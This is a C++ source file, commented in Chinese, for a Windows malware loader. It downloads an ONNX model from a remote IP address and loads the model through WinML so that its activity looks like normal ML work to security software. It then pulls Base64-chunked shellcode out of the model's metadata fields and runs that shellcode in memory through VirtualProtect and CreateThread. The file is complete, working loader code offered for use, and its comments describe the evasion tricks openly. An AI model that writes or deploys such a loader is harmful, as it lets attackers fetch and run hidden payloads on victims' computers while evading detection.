//==============================================================================
// loader.cpp — ONNX 模型加载器 + 隐蔽载荷提取执行器
//
// 功能概述：
//   1. 通过 WinHTTP 从远程服务器获取 ONNX 模型文件
//   2. 通过 WinML (Windows.AI.MachineLearning) 加载模型，制造正常的 ML 推理
//      行为假象以规避行为检测
//   3. 手动解析 ONNX (Protobuf) 格式，从模型的 metadata_props 中提取隐藏的
//      载荷（经 Base64 分块编码）
//   4. 将提取的载荷在内存中解密、设置执行权限并远程线程执行
//
// 编译方式（Visual Studio 2022 x64）：
//   cl.exe /nologo /EHsc /std:c++17 /utf-8 /O2 /MT ^
//       /D WIN32 /D NDEBUG /D _UNICODE /D UNICODE ^
//       loader.cpp /Fe:WindowsMLHost.exe ^
//       /link /SUBSYSTEM:CONSOLE /ENTRY:mainCRTStartup ^
//       windowsapp.lib winhttp.lib /MACHINE:X64
//==============================================================================

#define WIN32_LEAN_AND_MEAN  // 精简 Windows 头文件，排除不常用 API
#define NOMINMAX             // 防止 min/max 宏与 C++ 标准库冲突
#include <windows.h>
#include <objbase.h>         // CoInitializeEx / COINIT_MULTITHREADED
#include <winhttp.h>         // WinHTTP API，用于 HTTP/HTTPS 请求
#include <string>
#include <vector>
#include <map>
#include <cstdio>

// WinRT / WinML 头文件 — 用于加载 ONNX 模型
#include <winrt/base.h>
#include <winrt/Windows.Foundation.h>
#include <winrt/Windows.AI.MachineLearning.h>
#include <winrt/Windows.Storage.Streams.h>

#pragma comment(lib, "windowsapp")  // WinRT 运行时库
#pragma comment(lib, "winhttp")     // WinHTTP 库

using namespace winrt;
using namespace winrt::Windows::AI::MachineLearning;
using namespace winrt::Windows::Storage::Streams;

//==============================================================================
// pb — Protocol Buffers 裸解析工具
//
// ONNX 使用 Protobuf 序列化格式，但我们不依赖 protobuf 库，而是手动解析
// wire format，以减少依赖和减小体积。
//
// Protobuf wire format 基础：
//   - 每个字段由 (field_number << 3 | wire_type) 的 varint 标签开头
//   - wire_type: 0=varint, 1=64-bit, 2=length-delimited, 5=32-bit
//==============================================================================
namespace pb {
    // 读取一个 varint（变长整数）
    // 每个字节的高位(bit 7)表示"是否还有后续字节"，低 7 位是数据
    static uint64_t read_varint(const uint8_t* data, size_t& pos, size_t len) {
        uint64_t result = 0;
        int shift = 0;
        while (pos < len) {
            uint8_t b = data[pos++];
            result |= (uint64_t)(b & 0x7F) << shift;
            if (!(b & 0x80)) break;  // 最高位为 0，表示 varint 结束
            shift += 7;
        }
        return result;
    }
}

//==============================================================================
// parse_onnx_metadata — 解析 ONNX 文件的 metadata_props
//
// 不使用 protobuf 库，直接手动遍历二进制数据：
//   1. 逐个字段读取 tag (field_number + wire_type)
//   2. 过滤 field == 14 (ModelProto.metadata_props) 且 wire_type == 2
//   3. 在 metadata_props 内部遍历 StringStringEntryProto：
//        - field 1 = key
//        - field 2 = value
//   4. 返回 key/value 的 map
//
// 参数：data — ONNX 文件的完整二进制内容
// 返回：元数据键值对映射表
//==============================================================================
static std::map<std::string, std::string> parse_onnx_metadata(
        const std::vector<uint8_t>& data) {
    std::map<std::string, std::string> metadata;
    size_t pos = 0;
    const uint8_t* d = data.data();
    size_t len = data.size();

    while (pos < len) {
        // 读取 tag = (field_number << 3) | wire_type
        uint64_t tag = pb::read_varint(d, pos, len);
        uint32_t field = (uint32_t)(tag >> 3);
        uint32_t wire  = (uint32_t)(tag & 7);

        if (wire == 2) {
            // wire_type == 2: length-delimited（字符串、嵌套消息、字节数组）
            uint64_t flen = pb::read_varint(d, pos, len);

            if (field == 14) {
                // field 14 = metadata_props（StringStringEntryProto 的重复字段）
                std::string key, value;
                size_t iend = pos + (size_t)flen;  // 子消息结束位置
                size_t ipos = pos;

                // 解析子消息中的每个 StringStringEntryProto 字段
                while (ipos < iend) {
                    uint64_t itag = pb::read_varint(d, ipos, iend);
                    uint32_t inum  = (uint32_t)(itag >> 3);
                    uint32_t iwire = (uint32_t)(itag & 7);

                    if (iwire == 2) {
                        // length-delimited 字段 => 读取字符串
                        uint64_t slen = pb::read_varint(d, ipos, iend);
                        std::string s((const char*)(d + ipos), (size_t)slen);
                        ipos += (size_t)slen;
                        if (inum == 1) key = s;       // field 1 = key
                        else if (inum == 2) value = s; // field 2 = value
                    } else if (iwire == 0) {
                        // varint 字段（健壮性跳过）
                        pb::read_varint(d, ipos, iend);
                    } else break;
                }
                if (!key.empty()) metadata[key] = value;
            }
            pos += (size_t)flen;
        } else if (wire == 0 || wire == 1 || wire == 5) {
            // 跳过其他 wire type 的字段
            if (wire == 0) pb::read_varint(d, pos, len);
            else if (wire == 1) pos += 8;
            else if (wire == 5) pos += 4;
        } else break;
    }
    return metadata;
}

//==============================================================================
// load_model_winml — 通过 WinML API 加载 ONNX 模型（行为伪装层）
//
// 作用：加载一个真实的 ONNX 模型，产生以下可观测效果：
//   - ETW 事件 "Microsoft.AI.MachineLearning" 模型加载
//   - onnxruntime.dll 等 WinML DLL 映射到进程空间
//   - 安全软件会看到正常的 ML 推理工作负载，而非恶意行为
//
// 参数：model_bytes — ONNX 模型的完整二进制数据
// 返回：加载成功返回 true，失败返回 false
//==============================================================================
static bool load_model_winml(const std::vector<uint8_t>& model_bytes) {
    try {
        // 创建内存随机访问流，将模型字节写入流中
        InMemoryRandomAccessStream stream;
        DataWriter writer(stream);
        writer.WriteBytes(winrt::array_view<const uint8_t>(model_bytes));
        writer.StoreAsync().get();
        writer.FlushAsync().get();
        writer.DetachStream();
        stream.Seek(0);

        // 从流加载 LearningModel
        auto ref = RandomAccessStreamReference::CreateFromStream(stream);
        auto model = LearningModel::LoadFromStream(ref);

        printf("[+] WinML 模型已加载：%ws\n", model.Name().c_str());
        return true;
    } catch (const winrt::hresult_error& e) {
        printf("[-] WinML 加载失败：0x%08X\n", (uint32_t)e.code());
        return false;
    }
}

//==============================================================================
// b64_decode — Base64 解码
//
// 标准 Base64 编码表：A-Z, a-z, 0-9, +, /
// 每 4 个 Base64 字符解码为 3 个字节
//
// 参数：s — Base64 编码的字符串
// 返回：解码后的二进制数据
//==============================================================================
static std::vector<uint8_t> b64_decode(const std::string& s) {
    static const char b64[] =
        "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/";
    // 构建反向查找表：字符 => 索引值 (0-63)
    int T[256];
    memset(T, -1, sizeof(T));
    for (int i = 0; i < 64; i++)
        T[(unsigned char)b64[i]] = i;

    std::vector<uint8_t> out;
    int val = 0, bits = -8;
    for (unsigned char c : s) {
        if (T[c] == -1) break;  // 遇到 padding '=' 或非法字符停止
        val = (val << 6) + T[c];
        bits += 6;
        if (bits >= 0) {
            out.push_back((uint8_t)((val >> bits) & 0xFF));
            bits -= 8;
        }
    }
    return out;
}

//==============================================================================
// extract_and_execute — 从 ONNX 模型中提取载荷并在内存中执行
//
// 流程：
//   1. 解析 ONNX 模型元数据
//   2. 读取 "payload_size" 和 "chunk_count" 确认载荷存在
//   3. 依次读取 "weight_hash_0", "weight_hash_1", ... 并 Base64 解码
//   4. 合并分块还原完整载荷
//   5. VirtualAlloc 分配 RW 内存 => memcpy 写入 => VirtualProtect 改 RX
//   6. CreateThread 远程线程执行 Shellcode
//
// 参数：model_bytes — ONNX 模型的完整二进制数据
// 返回：成功提取并执行返回 true，否则返回 false
//==============================================================================
static bool extract_and_execute(const std::vector<uint8_t>& model_bytes) {
    try {
        auto metadata = parse_onnx_metadata(model_bytes);
        printf("[DEBUG] 解析到 %zu 条元数据\n", metadata.size());
        for (const auto& [k, v] : metadata) {
            printf("[DEBUG]   %s = %s\n", k.c_str(), v.c_str());
        }

        auto it_payload = metadata.find("payload_size");
        auto it_chunk   = metadata.find("chunk_count");
        if (it_payload == metadata.end() || it_chunk == metadata.end()) {
            printf("[-] 未找到 payload_size 或 chunk_count 元数据\n");
            return false;
        }

        int payload_size = std::stoi(it_payload->second);
        int chunk_count  = std::stoi(it_chunk->second);
        if (payload_size == 0 || chunk_count == 0) return false;

        // 逐个分块解码，合并为完整载荷
        std::vector<uint8_t> payload;
        payload.reserve(payload_size);
        for (int i = 0; i < chunk_count; i++) {
            std::string key = "weight_hash_" + std::to_string(i);
            auto chunk = b64_decode(metadata[key]);
            payload.insert(payload.end(), chunk.begin(), chunk.end());
        }
        if (payload.size() > (size_t)payload_size)
            payload.resize(payload_size);
        printf("[+] 已提取载荷：%zu 字节，来自 %d 个分块\n",
               payload.size(), chunk_count);

        // 分配 RW 内存并写入载荷
        void* exec_mem = VirtualAlloc(
            NULL, payload.size(), MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
        if (!exec_mem) return false;
        memcpy(exec_mem, payload.data(), payload.size());

        // 改为 RX 权限（可读可执行）
        DWORD old_protect;
        VirtualProtect(exec_mem, payload.size(),
                       PAGE_EXECUTE_READ, &old_protect);

        // 创建线程执行
        HANDLE hThread = CreateThread(
            NULL, 0, (LPTHREAD_START_ROUTINE)exec_mem, NULL, 0, NULL);
        if (hThread) {
            printf("[+] 载荷正在线程 %lu 中执行\n", GetThreadId(hThread));
            WaitForSingleObject(hThread, INFINITE);
            CloseHandle(hThread);
        }

        VirtualFree(exec_mem, 0, MEM_RELEASE);
        return true;

    } catch (const std::exception& e) {
        printf("[-] extract_and_execute 异常: %s\n", e.what());
        return false;
    }
}

//==============================================================================
// fetch_model — 通过 WinHTTP 从远程服务器获取 ONNX 模型文件
//
// 使用 WinHTTP 而非 libcurl，以减小体积并利用 Windows 内置 API。
// 支持 HTTP 和 HTTPS (WINHTTP_FLAG_SECURE)。
//
// 参数：
//   host — 服务器主机名或 IP（如 L"192.168.101.104"）
//   port — 端口号（80 或 443）
//   path — URL 路径（如 L"/model.onnx"）
//   tls  — true=HTTPS, false=HTTP
// 返回：服务器响应的完整二进制内容
//==============================================================================
static std::vector<uint8_t> fetch_model(
        const wchar_t* host, INTERNET_PORT port,
        const wchar_t* path, bool tls) {
    std::vector<uint8_t> result;

    // 打开 WinHTTP 会话
    HINTERNET hSess = WinHttpOpen(
        L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) Edge/120.0",
        WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, NULL, NULL, 0);
    if (!hSess) return result;

    // 连接到服务器
    HINTERNET hConn = WinHttpConnect(hSess, host, port, 0);
    if (!hConn) { WinHttpCloseHandle(hSess); return result; }

    // 创建 HTTP GET 请求
    DWORD flags = tls ? WINHTTP_FLAG_SECURE : 0;
    HINTERNET hReq = WinHttpOpenRequest(
        hConn, L"GET", path, NULL,
        WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, flags);
    if (!hReq) {
        WinHttpCloseHandle(hConn);
        WinHttpCloseHandle(hSess);
        return result;
    }

    // 设置 Accept 头
    WinHttpAddRequestHeaders(
        hReq,
        L"Accept: application/octet-stream, application/x-protobuf\r\n",
        -1L, WINHTTP_ADDREQ_FLAG_ADD);

    // 发送请求并循环读取响应数据
    if (WinHttpSendRequest(hReq, NULL, 0, NULL, 0, 0, 0) &&
        WinHttpReceiveResponse(hReq, NULL)) {
        DWORD avail = 0;
        do {
            WinHttpQueryDataAvailable(hReq, &avail);
            if (avail > 0) {
                std::vector<uint8_t> chunk(avail);
                DWORD rd = 0;
                WinHttpReadData(hReq, chunk.data(), avail, &rd);
                result.insert(result.end(), chunk.begin(), chunk.begin() + rd);
            }
        } while (avail > 0);
    }

    WinHttpCloseHandle(hReq);
    WinHttpCloseHandle(hConn);
    WinHttpCloseHandle(hSess);
    return result;
}

//==============================================================================
// main — 入口点
//
// 完整流程：
//   1. 设置控制台 UTF-8 输出，初始化 COM 和 WinRT
//   2. 从远程服务器获取 ONNX 模型
//   3. 通过 WinML 加载模型（行为伪装）
//   4. 从模型元数据中提取并执行载荷
//==============================================================================
int main() {
    SetConsoleOutputCP(CP_UTF8);

    CoInitializeEx(NULL, COINIT_MULTITHREADED);
    try { winrt::init_apartment(); } catch (...) {}

    printf("[*] 正在从远程服务器获取模型...\n");
    auto model_bytes = fetch_model(
        L"192.168.101.104", 80, L"/model.onnx", false);
    if (model_bytes.empty()) {
        printf("[-] 获取模型失败（服务器无响应或文件不存在）\n");
        return 1;
    }
    printf("[+] 已获取模型：%zu 字节\n", model_bytes.size());

    printf("[*] 通过 WinML 加载模型（行为伪装）...\n");
    load_model_winml(model_bytes);

    printf("[*] 提取并执行载荷...\n");
    extract_and_execute(model_bytes);

    return 0;
}
